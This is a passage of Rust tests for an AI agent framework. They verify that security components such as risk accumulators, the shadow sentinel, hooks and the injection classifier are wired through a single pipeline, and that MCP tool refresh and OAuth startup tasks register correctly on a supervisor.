            for name in SETTER_NAMES {
                // Word/`.`-anchored: a leading `.` excludes the setter's own `pub fn` definition
                // (never in these 4 files anyway) and requiring `(` immediately after `name`
                // excludes longer identifiers like `with_shadow_sentinel_sets_field(`.
                let needle = format!(".{name}(");
                if content.contains(&needle) {
                    violations.push(format!("{path}: inline `{needle}` call"));
                }
            }
        }

        assert!(
            violations.is_empty(),
            "security setters must only be called through apply_security_pipeline, found \
             inline calls bypassing it:\n{violations:#?}"
        );
    }

    /// #6581: `apply_security_pipeline` — the single call site all 4 entry points now share —
    /// must actually forward every field of a fully-populated `SecurityWiringInputs` onto the
    /// `Agent`, not drop any of them on the floor. This is the exact failure mode the
    /// consolidation defends against: D1 (`with_hooks_config` missing from serve), D2
    /// (`mcp_tool_ids_handle` built but never attached in serve), D3 (`with_enforcement_mode`
    /// inlined, bypassing the injection-classifier ordering constraint, in acp/serve).
    ///
    /// `Agent::services` is `pub(crate)` to `zeph-core`, so `Arc`-backed always-present fields
    /// (`trajectory_risk_slot`/`trajectory_signal_queue`/`memory_consent_trust_slot`, which have
    /// no `Option` to observe) are verified via `Arc::strong_count` — mirrors
    /// `wire_risk_chain_attaches_the_returned_accumulator_to_the_executor` above — and every
    /// other field via `Agent::security_wiring_snapshot()`.
    #[tokio::test]
    #[expect(
        clippy::too_many_lines,
        reason = "apply_security_pipeline_wires_every_field keeps ordered steps together because they share state and control flow"
    )] // exhaustively constructs + asserts every field once
    async fn apply_security_pipeline_wires_every_field() {
        let agent = make_agent();

        let risk_chain_accumulator = Arc::new(zeph_tools::RiskChainAccumulator::new(
            None,
            &zeph_config::tools::ShellConfig::default(),
        ));
        let typed_pages_state = Arc::new(zeph_context::typed_page::TypedPagesState {
            registry: zeph_context::typed_page::InvariantRegistry::default(),
            audit_sink: None,
            is_active: false,
        });
        let trajectory_risk_slot: zeph_tools::TrajectoryRiskSlot =
            Arc::new(parking_lot::RwLock::new(zeph_tools::RiskLevel::Calm));
        let trajectory_signal_queue: zeph_tools::RiskSignalQueue =
            Arc::new(parking_lot::Mutex::new(Vec::new()));
        let memory_consent_trust_slot: zeph_core::memory_tools::MemoryConsentTrustSlot =
            Arc::new(parking_lot::RwLock::new(0u8));
        let (mcp_tool_list, _mcp_tool_reader) = zeph_mcp::McpToolList::new(Vec::new());

        let store = zeph_core::agent::shadow_sentinel::ShadowEventStore::new(memory_pool().await);
        let probe = zeph_core::agent::shadow_sentinel::LlmSafetyProbe::new(
            Arc::new(offline_provider()),
            1_000,
            false,
        );
        let shadow_sentinel = Arc::new(zeph_core::agent::shadow_sentinel::ShadowSentinel::new(
            store,
            Box::new(probe),
            zeph_config::ShadowSentinelConfig::default(),
            "test-session",
        ));

        #[cfg(feature = "classifiers")]
        let classifiers_config = zeph_core::config::ClassifiersConfig {
            enabled: true,
            scan_user_input: true,
            enforcement_mode: zeph_config::InjectionEnforcementMode::Block,
            ..Default::default()
        };

        let inputs = SecurityWiringInputs {
            risk_chain_accumulator: Arc::clone(&risk_chain_accumulator),
            mage_accumulator_config: zeph_config::TrajectoryRiskAccumulatorConfig {
                enabled: true,
                ..Default::default()
            },
            typed_pages_state: Some(Arc::clone(&typed_pages_state)),
            trajectory_risk_slot: Arc::clone(&trajectory_risk_slot),
            trajectory_signal_queue: Arc::clone(&trajectory_signal_queue),
            trajectory_config: zeph_config::TrajectorySentinelConfig::default(),
            memory_consent_trust_slot: Arc::clone(&memory_consent_trust_slot),
            shadow_sentinel: Some(Arc::clone(&shadow_sentinel)),
            vigil_config: zeph_config::VigilConfig::default(),
            hooks_config: Some(zeph_config::HooksConfig {
                turn_complete: vec![zeph_config::HookDef {
                    action: zeph_config::HookAction::Command {
                        command: "true".to_owned(),
                    },
                    timeout_secs: 30,
                    fail_closed: false,
                    r#if: None,
                }],
                ..Default::default()
            }),
            mcp_tool_list,
            #[cfg(feature = "classifiers")]
            classifiers_config,
            llm_classifier: Some(zeph_llm::classifier::llm::LlmClassifier::new(Arc::new(
                offline_provider(),
            ))),
        };

        let agent = apply_security_pipeline(agent, inputs);

        assert_eq!(
            Arc::strong_count(&risk_chain_accumulator),
            2,
            "apply_security_pipeline must store the accumulator via with_risk_chain_accumulator"
        );
        assert_eq!(
            Arc::strong_count(&typed_pages_state),
            2,
            "apply_security_pipeline must store the state via with_typed_pages_state"
        );
        assert_eq!(
            Arc::strong_count(&trajectory_risk_slot),
            2,
            "apply_security_pipeline must store the slot via with_trajectory_risk_slot"
        );
        assert_eq!(
            Arc::strong_count(&trajectory_signal_queue),
            2,
            "apply_security_pipeline must store the queue via with_signal_queue"
        );
        assert_eq!(
            Arc::strong_count(&memory_consent_trust_slot),
            2,
            "apply_security_pipeline must store the slot via with_memory_consent_trust_slot"
        );
        assert_eq!(
            Arc::strong_count(&shadow_sentinel),
            2,
            "apply_security_pipeline must store the sentinel via with_shadow_sentinel"
        );

        let snapshot = agent.security_wiring_snapshot();
        assert!(snapshot.risk_chain_accumulator);
        assert!(snapshot.mage_accumulator_enabled);
        assert!(snapshot.typed_pages_state);
        assert!(snapshot.shadow_sentinel);
        assert!(snapshot.vigil_config);
        assert!(snapshot.hooks_config);
        assert!(snapshot.mcp_tool_list);
        assert!(snapshot.llm_classifier);
        #[cfg(feature = "classifiers")]
        {
            assert!(snapshot.injection_classifier);
            assert!(snapshot.enforcement_mode_blocking);
            assert!(snapshot.scan_user_input);
        }

        drop(agent);
        assert_eq!(
            Arc::strong_count(&risk_chain_accumulator),
            1,
            "dropping the Agent must release its clone of the risk-chain accumulator"
        );
        assert_eq!(
            Arc::strong_count(&typed_pages_state),
            1,
            "dropping the Agent must release its clone of the typed-pages state"
        );
        assert_eq!(
            Arc::strong_count(&trajectory_risk_slot),
            1,
            "dropping the Agent must release its clone of the trajectory risk slot"
        );
        assert_eq!(
            Arc::strong_count(&trajectory_signal_queue),
            1,
            "dropping the Agent must release its clone of the trajectory signal queue"
        );
        assert_eq!(
            Arc::strong_count(&memory_consent_trust_slot),
            1,
            "dropping the Agent must release its clone of the memory-consent trust slot"
        );
        assert_eq!(
            Arc::strong_count(&shadow_sentinel),
            1,
            "dropping the Agent must release its clone of the shadow sentinel"
        );
    }

    fn mcp_tool(server: &str, name: &str) -> zeph_mcp::McpTool {
        zeph_mcp::McpTool {
            server_id: server.into(),
            name: name.to_owned(),
            description: String::new(),
            input_schema: serde_json::json!({}),
            output_schema: None,
            security_meta: zeph_mcp::ToolSecurityMeta::default(),
        }
    }

    /// #7111: the entry points (runner, daemon, ACP) rely on this helper to subscribe before the
    /// refresh task starts and to register that task on the session supervisor.
    #[tokio::test]
    async fn start_mcp_tool_refresh_subscribes_and_registers_the_refresh_task() {
        let manager =
            crate::bootstrap::create_mcp_manager_with_vault(&Config::default(), false, None);
        let supervisor =
            zeph_common::TaskSupervisor::new(tokio_util::sync::CancellationToken::new());

        let mut rx = start_mcp_tool_refresh(&manager, Some(&supervisor), true);

        assert!(
            supervisor
                .snapshot()
                .iter()
                .any(|t| &*t.name == "mcp.refresh_task"),
            "refresh task must be registered on the supervisor"
        );
        manager.publish_tools_for_testing(vec![mcp_tool("srv", "t")]);
        assert!(
            rx.has_changed().unwrap(),
            "receiver must see later publishes"
        );
        assert_eq!(rx.borrow_and_update().len(), 1);
    }

    #[tokio::test]
    async fn start_mcp_tool_refresh_disabled_still_subscribes_but_spawns_nothing() {
        let manager =
            crate::bootstrap::create_mcp_manager_with_vault(&Config::default(), false, None);
        let supervisor =
            zeph_common::TaskSupervisor::new(tokio_util::sync::CancellationToken::new());

        let rx = start_mcp_tool_refresh(&manager, Some(&supervisor), false);

        assert_eq!(supervisor.active_count(), 0);
        manager.publish_tools_for_testing(vec![mcp_tool("srv", "t")]);
        assert!(rx.has_changed().unwrap());
    }

    #[cfg(any(feature = "a2a", feature = "acp"))]
    fn oauth_config() -> Config {
        let mut config = Config::default();
        config.mcp.servers = vec![
            toml::from_str(
                "id = \"remote\"\nurl = \"http://127.0.0.1:1/mcp\"\n\
                 [oauth]\nenabled = true\ntoken_storage = \"memory\"",
            )
            .expect("OAuth server config"),
        ];
        config
    }

    /// Run `start_mcp_oauth_connect` once per role on its own supervisor and return how many of
    /// them registered the OAuth task.
    #[cfg(any(feature = "a2a", feature = "acp"))]
    fn oauth_tasks(config: &Config, roles: &[OAuthStartup]) -> usize {
        roles
            .iter()
            .map(|&role| {
                let manager = Arc::new(crate::bootstrap::create_mcp_manager_with_vault(
                    config, false, None,
                ));
                let supervisor =
                    zeph_common::TaskSupervisor::new(tokio_util::sync::CancellationToken::new());
                start_mcp_oauth_connect(&manager, &supervisor, config, role);
                supervisor
                    .snapshot()
                    .iter()
                    .filter(|t| &*t.name == MCP_OAUTH_TASK)
                    .count()
            })
            .sum()
    }

    #[cfg(any(feature = "a2a", feature = "acp"))]
    #[tokio::test]
    async fn mcp_oauth_connect_is_registered_on_the_supervisor() {
        assert_eq!(oauth_tasks(&oauth_config(), &[OAuthStartup::Connect]), 1);
    }

    #[cfg(any(feature = "a2a", feature = "acp"))]
    #[tokio::test]
    #[tracing_test::traced_test]
    async fn mcp_oauth_connect_runs_once_for_two_transports_of_one_process() {
        let roles = [OAuthStartup::Connect, OAuthStartup::LeaveToSibling];
        assert_eq!(oauth_tasks(&oauth_config(), &roles), 1);
        assert!(logs_contain("remote"), "the skipped server must be named");
    }

    #[cfg(any(feature = "a2a", feature = "acp"))]
    #[tokio::test]
    async fn mcp_oauth_connect_spawns_nothing_in_safe_mode_or_without_oauth_servers() {
        let mut safe = oauth_config();
        safe.cli.safe_mode = true;
        assert_eq!(oauth_tasks(&safe, &[OAuthStartup::Connect]), 0);
        assert_eq!(oauth_tasks(&Config::default(), &[OAuthStartup::Connect]), 0);
    }
}
